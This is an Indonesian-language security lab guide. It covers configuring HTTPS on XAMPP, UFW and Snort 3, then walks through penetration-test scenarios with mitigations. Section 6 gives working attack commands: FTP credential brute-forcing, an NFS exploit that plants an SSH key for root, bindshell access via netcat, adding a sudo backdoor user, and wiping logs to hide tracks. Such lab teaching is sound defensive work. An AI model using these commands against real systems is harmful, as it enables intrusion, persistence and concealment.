# Panduan Lengkap Reaktualisasi & Konfigurasi Keamanan Sistem
Dokumen ini merupakan panduan komprehensif langkah demi langkah untuk membangun kembali lingkungan laboratorium Keamanan Sistem, mencakup konfigurasi server web aman (HTTPS), pengaturan Network Intrusion Detection System (NIDS), konfigurasi Firewall (UFW), serta pemetaan skenario pengujian penetrasi (Ethical Hacking) beserta langkah-langkah mitigasinya.

---

## 1. Konfigurasi Lingkungan & Jaringan Virtual Machine (VM)

### 1.1 Persiapan Awal
*   **Virtualization Hypervisor**: Oracle VM VirtualBox (versi terbaru direkomendasikan).
*   **Operating System**: Ubuntu Desktop 25.04 (atau versi stabil lainnya).
*   **Spesifikasi Minimum VM**:
    *   **CPU**: 3 Core.
    *   **RAM**: 5000 MB.
    *   **Storage**: 20 GB.

### 1.2 Konfigurasi Antarmuka Jaringan (Network Interface)
Agar virtual machine dapat diakses secara lokal dalam jaringan rumah/host, network adapter harus dikonfigurasi sebagai **Bridged Adapter**.

1.  Buka VirtualBox, klik kanan pada VM Anda -> **Settings...** -> **Network**.
2.  Ubah dropdown **Attached to** menjadi **Bridged Adapter**, lalu pilih nama interface fisik yang terhubung ke jaringan lokal Anda (misalnya interface Wi-Fi atau Ethernet).
3.  Jalankan VM, lalu atur alamat IP statis untuk memastikan stabilitas koneksi server. Edit file konfigurasi Netplan:
    ```bash
    sudo nano /etc/netplan/01-network-manager-all.yaml
    ```
4.  Sesuaikan isinya dengan parameter berikut (ubah nama interface `enp0s3` atau sesuaikan dengan output perintah `ip a`):
    ```yaml
    network:
      version: 2
      renderer: NetworkManager
      ethernets:
        enp0s3:
          dhcp4: no
          addresses:
            - 192.168.1.156/24
          nameservers:
            addresses:
              - 8.8.8.8
              - 1.1.1.1
          routes:
            - to: 0.0.0.0/0
              via: 192.168.1.1
    ```
5.  Simpan file dan terapkan konfigurasi:
    ```bash
    sudo netplan apply
    ```
6.  Lakukan pembaruan repositori dan sistem operasi untuk memastikan dependensi terbaru terpasang:
    ```bash
    sudo apt-get update
    ```

---

## 2. Pemasangan & Konfigurasi Server Web (XAMPP)

### 2.1 Instalasi XAMPP
1.  Unduh paket installer XAMPP untuk Linux (`xampp-linux-x64-x.y.z-installer.run`) dari situs resmi Apache Friends.
2.  Buka terminal, masuk ke direktori unduhan (biasanya `/home/username/Downloads`) dan jalankan perintah berikut untuk mengeksekusi installer:
    ```bash
    sudo chmod +x xampp-linux-x64-8.1.5-0-installer.run
    sudo ./xampp-linux-x64-8.1.5-0-installer.run
    ```
3.  Ikuti petunjuk installer grafis hingga selesai (terpasang di direktori default `/opt/lampp`).

### 2.2 Menjalankan Layanan & Inisialisasi Database
1.  Hentikan layanan Apache dan MySQL bawaan sistem (jika ada) untuk menghindari konflik port:
    ```bash
    sudo systemctl stop apache2
    sudo systemctl stop mysql
    ```
2.  Nyalakan layanan XAMPP:
    ```bash
    sudo /opt/lampp/lampp start
    ```
3.  Masuk ke konsol MariaDB (MySQL) sebagai user root:
    ```bash
    sudo /opt/lampp/bin/mysql -u root
    ```
4.  Di dalam konsol MariaDB, jalankan perintah SQL berikut untuk membuat database `phplogin` beserta tabel `accounts`:
    ```sql
    CREATE DATABASE phplogin;
    USE phplogin;

    CREATE TABLE accounts (
      id INT AUTO_INCREMENT PRIMARY KEY,
      username VARCHAR(255) NOT NULL UNIQUE,
      password VARCHAR(255) NOT NULL,
      email VARCHAR(255),
      fullname VARCHAR(255),
      pass_salt VARCHAR(64)
    );

    DESCRIBE accounts;
    EXIT;
    ```

### 2.3 Pemasangan Source Code Website
1.  Unduh atau klon source code sistem autentikasi PHP ke direktori XAMPP htdocs:
    ```bash
    git clone https://github.com/your-repo/phplogin.git /opt/lampp/htdocs/phplogin
    ```
2.  Ubah kepemilikan direktori tersebut ke pengguna server web Apache (`www-data`) agar proses web dapat mengakses file secara aman:
    ```bash
    sudo chown -R www-data:www-data /opt/lampp/htdocs/phplogin
    ```

---

## 3. Konfigurasi Protokol HTTPS (SSL/TLS) pada Web Server

Untuk mengenkripsi pertukaran data antara browser dan web server, pasang sertifikat SSL/TLS (Self-Signed) dengan langkah-langkah berikut:

### 3.1 Pembuatan Sertifikat SSL
1.  Buat direktori penyimpanan kunci privat (private key) dan sertifikat (certificate) di Apache:
    ```bash
    sudo mkdir -p /opt/lampp/etc/ssl.key/
    sudo mkdir -p /opt/lampp/etc/ssl.crt/
    ```
2.  Generate kunci privat RSA 2048-bit dan sertifikat digital self-signed yang valid selama 365 hari menggunakan OpenSSL:
    ```bash
    sudo openssl req -x509 -nodes -days 365 -newkey rsa:2048 \
      -keyout /opt/lampp/etc/ssl.key/server.key \
      -out /opt/lampp/etc/ssl.crt/server.crt
    ```
3.  Isi informasi sertifikat saat diminta. Pastikan nilai **Common Name** diisi dengan alamat IP server web Anda (misalnya `192.168.1.156`):
    *   *Country Name*: ID
    *   *State or Province Name*: Banten
    *   *Locality Name*: Tangerang
    *   *Organization Name*: MyXAMPPServer
    *   *Common Name*: 192.168.1.156

### 3.2 Integrasi Sertifikat di Apache Konfigurasi
1.  Buka file konfigurasi SSL virtual host Apache:
    ```bash
    sudo nano /opt/lampp/etc/extra/httpd-ssl.conf
    ```
2.  Pastikan parameter direktori dokumen dan file sertifikat mengarah ke lokasi yang benar:
    ```apache
    DocumentRoot "/opt/lampp/htdocs"
    ServerName 192.168.1.156:443
    
    SSLCertificateFile "/opt/lampp/etc/ssl.crt/server.crt"
    SSLCertificateKeyFile "/opt/lampp/etc/ssl.key/server.key"
    ```
3.  Buka file konfigurasi utama Apache:
    ```bash
    sudo nano /opt/lampp/etc/httpd.conf
    ```
4.  Pastikan modul SSL telah diaktifkan dengan menghapus tanda komentar (`#`) pada baris berikut:
    ```apache
    LoadModule ssl_module modules/mod_ssl.so
    ```
5.  Serta pastikan file konfigurasi SSL tambahan ikut dimuat dengan menghapus tanda komentar (`#`) pada baris berikut:
    ```apache
    Include etc/extra/httpd-ssl.conf
    ```
6.  Restart layanan XAMPP untuk menerapkan konfigurasi:
    ```bash
    sudo /opt/lampp/lampp restart
    ```

---

## 4. Konfigurasi Firewall Sistem (UFW)

Gunakan **Uncomplicated Firewall (UFW)** sebagai filter pertahanan tingkat jaringan untuk membatasi akses port.

1.  Pasang paket UFW (jika belum terpasang):
    ```bash
    sudo apt-get install ufw -y
    ```
2.  Izinkan lalu lintas HTTP (port 80/tcp) untuk keperluan redirect:
    ```bash
    sudo ufw allow 80/tcp comment 'Allow HTTP'
    ```
3.  Izinkan lalu lintas HTTPS (port 443/tcp) untuk akses web aman:
    ```bash
    sudo ufw allow 443/tcp comment 'Allow HTTPS'
    ```
4.  Blokir port alternatif web yang sering disalahgunakan (misalnya port 8080/tcp):
    ```bash
    sudo ufw deny 8080/tcp comment 'Block HTTP-alt'
    ```
5.  Batasi percobaan login SSH (port 22/tcp) untuk meredam serangan brute-force:
    ```bash
    sudo ufw limit 22/tcp comment 'Rate limit SSH'
    ```
6.  Aktifkan firewall:
    ```bash
    sudo ufw enable
    ```
7.  Periksa status detail aturan firewall yang sedang berjalan:
    ```bash
    sudo ufw status verbose
    ```

---

## 5. Pemasangan & Konfigurasi Network Intrusion Detection System (Snort 3)

### 5.1 Instalasi Dependensi Snort 3
Kompilasi Snort 3 membutuhkan sejumlah pustaka sistem. Pasang seluruh pustaka prasyarat berikut:
```bash
sudo apt install build-essential libpcap-dev libpcre2-dev libpcre3-dev \
  libnet1-dev zlib1g-dev luajit hwloc libdumbnet-dev bison flex \
  liblzma-dev openssl libssl-dev pkg-config libhwloc-dev cmake \
  cpputest libsqlite3-dev uuid-dev libcmocka-dev libnetfilter-queue-dev \
  libmnl-dev autotools-dev libluajit-5.1-dev libunwind-dev libunwind-dev -y
```

### 5.2 Kompilasi `libdaq` (Data Acquisition Library)
DAQ merupakan pustaka penangkapan paket data jaringan yang dibutuhkan oleh Snort.
```bash
git clone https://github.com/snort3/libdaq.git
cd libdaq
./bootstrap
./configure
make
sudo make install
cd ..
```

### 5.3 Kompilasi `gperftools` (Google Performance Tools)
gperftools digunakan untuk mengoptimalkan alokasi memori Snort thread.
```bash
wget https://github.com/gperftools/gperftools/releases/download/gperftools-2.9.1/gperftools-2.9.1.tar.gz
tar -xzvf gperftools-2.9.1.tar.gz
cd gperftools-2.9.1
./configure
make
sudo make install
cd ..
```

### 5.4 Kompilasi & Instalasi Snort 3
1.  Unduh source code Snort 3 dari GitHub:
    ```bash
    wget https://github.com/snort3/snort3/archive/refs/heads/master.zip -O snort3-master.zip
    unzip snort3-master.zip
    cd snort3-master
    ```
2.  Jalankan skrip CMake dan kompilasi proyek:
    ```bash
    ./configure_cmake.sh --prefix=/usr/local --with-daq-includes=/usr/local/include --with-daq-libraries=/usr/local/lib
    cd build
    make
    sudo make install
    ```
3.  Muat ulang konfigurasi pustaka dinamis sistem:
    ```bash
    sudo ldconfig
    ```
4.  Verifikasi instalasi Snort dengan memeriksa versinya:
    ```bash
    snort -V
    ```

### 5.5 Integrasi Pulledpork untuk Update Rules Otomatis
Pulledpork digunakan untuk mengunduh dan menyinkronkan aturan deteksi resmi dari komunitas Snort.
1.  Unduh dan salin skrip Pulledpork ke direktori sistem:
    ```bash
    wget https://github.com/shirkdog/pulledpork/archive/master.zip -O pulledpork-master.zip
    unzip pulledpork-master.zip
    cd pulledpork-master
    sudo cp pulledpork.pl /usr/local/bin/
    sudo chmod +x /usr/local/bin/pulledpork.pl
    ```
2.  Edit file konfigurasi Pulledpork:
    ```bash
    sudo nano /usr/local/etc/pulledpork.conf
    ```
    *   Tentukan path file konfigurasi Snort:
        ```ini
        config_path=/usr/local/etc/snort/snort.lua
        ```
    *   Masukkan URL aturan beserta kode Oinkcode Anda yang didapat dari akun snort.org:
        ```ini
        rule_url=https://www.snort.org/reg-rules/|snortrules-snapshot-3700.tar.gz|<oinkcode>
        ```

### 5.6 Penulisan Custom Rules & Konfigurasi Snort.lua
1.  Buat berkas aturan lokal kustom (`local.rules`):
    ```bash
    sudo nano /usr/local/etc/snort/local.rules
    ```
2.  Tulis aturan berikut untuk mendeteksi serangan **Ping Flood (ICMP DoS)** dan mendeteksi upaya pemindaian port alternatif (**Port Scanning 8080**):
    ```text
    # Aturan 1: Deteksi ping flood (bila menerima lebih dari 20 paket ICMP Echo Request dalam 10 detik dari IP asal yang sama)
    alert icmp any any -> $HOME_NET any (msg:"Ping flood attempt"; itype:8; detection_filter:track by_src, count 20, seconds 10; sid:400001; rev:1;)

    # Aturan 2: Deteksi pemindaian port 8080
    alert tcp any any -> $HOME_NET 8080 (msg:"Attempted access to port 8080"; flags:S; sid:400002; rev:1;)
    ```
3.  Sambungkan berkas aturan lokal ini ke file konfigurasi utama Snort:
    ```bash
    sudo nano /usr/local/etc/snort/snort.lua
    ```
    Cari bagian `ips` dan tambahkan baris `include` seperti di bawah ini:
    ```lua
    ips =
    {
        -- enable decoder and inspector alerts
        enable_builtin_rules = true,
        
        -- include local custom rules file
        include = '/usr/local/etc/snort/local.rules'
    }
    ```
4.  Uji validitas file konfigurasi Snort:
    ```bash
    sudo snort -c /usr/local/etc/snort/snort.lua -R /usr/local/etc/snort/local.rules
    ```
5.  Jalankan Snort sebagai daemon (latar belakang) untuk memantau traffic interface jaringan secara real-time (ganti `enp0s3` dengan nama interface VM Anda):
    ```bash
    sudo snort -c /usr/local/etc/snort/snort.lua -R /usr/local/etc/snort/local.rules -i enp0s3 -D -A full
    ```

---

## 6. Skenario & Panduan Lab Ethical Hacking (Penetration Testing)

Berikut adalah panduan simulasi serangan (penetration testing) pada konfigurasi sistem target lama yang rentan, digunakan untuk memvalidasi efektivitas hardening.

### 6.1 Serangan Dictionary Attack pada Layanan FTP (Port 21)
Penyerang mencoba membobol kredensial login akun FTP menggunakan daftar kata sandi (wordlist).
*   **Command Hydra**:
    ```bash
    hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/xato-net-10-million-passwords-100.txt 192.168.1.156 ftp
    ```
*   **Command Medusa**:
    ```bash
    medusa -h 192.168.1.156 -u /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/xato-net-10-million-passwords-100.txt -M ftp
    ```
*   **Command Ncrack**:
    ```bash
    ncrack -v -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/seclists/Passwords/xato-net-10-million-passwords-100.txt ftp://192.168.1.156
    ```

### 6.2 Eksploitasi Miskonfigurasi Layanan NFS (Port 2049)
Jika layanan Network File System (NFS) mengekspor direktori root (`/`) dengan opsi wildcard `*` (siapa saja) tanpa pembatasan, penyerang dapat menanamkan kunci SSH publik mereka ke dalam direktori `/root/.ssh/authorized_keys` target.
1.  Periksa direktori ekspor NFS target dari mesin penyerang:
    ```bash
    showmount -e 192.168.1.156
    ```
2.  Mount direktori ekspor target ke folder lokal mesin penyerang:
    ```bash
    sudo mkdir -p /tmp/target_mount
    sudo mount -t nfs 192.168.1.156:/ /tmp/target_mount
    ```
3.  Generate pasangan kunci SSH baru di mesin penyerang:
    ```bash
    ssh-keygen -t rsa -b 2048 -f ~/.ssh/id_rsa
    ```
4.  Tanamkan kunci publik ke direktori root target:
    ```bash
    sudo mkdir -p /tmp/target_mount/root/.ssh/
    sudo chmod 700 /tmp/target_mount/root/.ssh/
    cat ~/.ssh/id_rsa.pub | sudo tee -a /tmp/target_mount/root/.ssh/authorized_keys
    sudo chmod 600 /tmp/target_mount/root/.ssh/authorized_keys
    ```
5.  Unmount direktori:
    ```bash
    sudo umount /tmp/target_mount
    ```
6.  Lakukan koneksi SSH ke target sebagai root tanpa password menggunakan kunci privat:
    ```bash
    ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedKeyTypes=+ssh-rsa root@192.168.1.156
    ```

### 6.3 Akses Backdoor via Bindshell Terbuka (Port 1524)
Jika sistem target menjalankan bindshell (misalnya sisa debugging port 1524), penyerang dapat terhubung langsung via netcat untuk mendapatkan shell akses root tanpa autentikasi.
```bash
nc 192.168.1.156 1524
```

### 6.4 Mempertahankan Akses (Maintaining Access) & Penghapusan Jejak (Clearing Tracks)
1.  **Maintaining Access**: Menambahkan user backdoor `fitran` dengan hak akses `sudo`:
    ```bash
    # Membuat pengguna baru
    useradd -m -s /bin/bash fitran
    passwd fitran
    # Memasukkan ke grup administrator (sudo)
    usermod -aG sudo fitran
    ```
2.  **Clearing Tracks**: Menghapus jejak shell history dan mengosongkan berkas log sistem:
    ```bash
    # Bersihkan history bash saat ini
    history -c && history -w
    # Jadwalkan perintah pengosongan berkas log utama 1 menit ke depan
    echo '>/var/log/auth.log && >/var/log/syslog && >/var/log/messages && >/var/log/wtmp && >/var/log/utmp && >/var/log/apache2/access.log && >/var/log/apache2/error.log' | at now + 1 minute
    ```

---

## 7. Langkah Mitigasi & Penguatan Keamanan Server (Mitigation)

Terapkan pertahanan berikut untuk mencegah skenario eksploitasi di atas:

### 7.1 Mitigasi Serangan FTP
1.  Nonaktifkan login tanpa password / anonim pada konfigurasi FTP server (`/etc/vsftpd.conf`):
    ```ini
    anonymous_enable=NO
    ```
2.  Pasang dan aktifkan **Fail2ban** untuk memblokir IP yang gagal melakukan autentikasi login berkali-kali secara otomatis:
    ```bash
    sudo apt-get install fail2ban -y
    sudo systemctl enable fail2ban
    sudo systemctl start fail2ban
    ```

### 7.2 Mitigasi Kerentanan NFS
Jangan pernah membagikan direktori root (`/`) ke publik (`*`). Batasi direktori ekspor hanya untuk folder tertentu dan IP spesifik, serta gunakan parameter `root_squash` agar klien yang terhubung dengan akses root diturunkan hak istimewanya menjadi pengguna biasa (`nobody`).
*   Buka konfigurasi NFS `/etc/exports`:
    ```bash
    sudo nano /etc/exports
    ```
*   Ubah baris konfigurasi yang rentan:
    ```text
    # BURUK (Sangat Rentan):
    # / *(rw,sync,no_root_squash)

    # BAIK (Aman): Hanya bagikan folder tertentu ke IP host penyerang/klien tepercaya
    /home/shared_folder 192.168.1.100(rw,sync,root_squash)
    ```
*   Terapkan konfigurasi NFS baru:
    ```bash
    sudo exportfs -ra
    ```

### 7.3 Penutupan Backdoor Bindshell
1.  Periksa ID Proses (PID) yang berjalan mendengarkan port 1524:
    ```bash
    sudo lsof -i :1524
    ```
2.  Hentikan proses backdoor tersebut secara paksa (ganti `<PID>` dengan nomor proses yang ditemukan):
    ```bash
    sudo kill -9 <PID>
    ```
3.  Periksa dan bersihkan skrip startup persistensi backdoor dari berkas `/etc/rc.local`, cron job (`crontab -e`), atau service systemd.

### 7.4 Pengerasan Layanan SSH (SSH Hardening)
Buka berkas konfigurasi daemon SSH (`/etc/ssh/sshd_config`):
```bash
sudo nano /etc/ssh/sshd_config
```
Konfigurasikan baris parameter berikut untuk menolak login langsung root dan memaksa penggunaan otentikasi kunci publik modern:
```ini
# Melarang login SSH sebagai user root langsung
PermitRootLogin no

# Menonaktifkan autentikasi password plaintext
PasswordAuthentication no

# Mengizinkan hanya autentikasi berbasis kunci publik
PubkeyAuthentication yes
```
Muat ulang layanan SSH:
```bash
sudo systemctl restart sshd
```
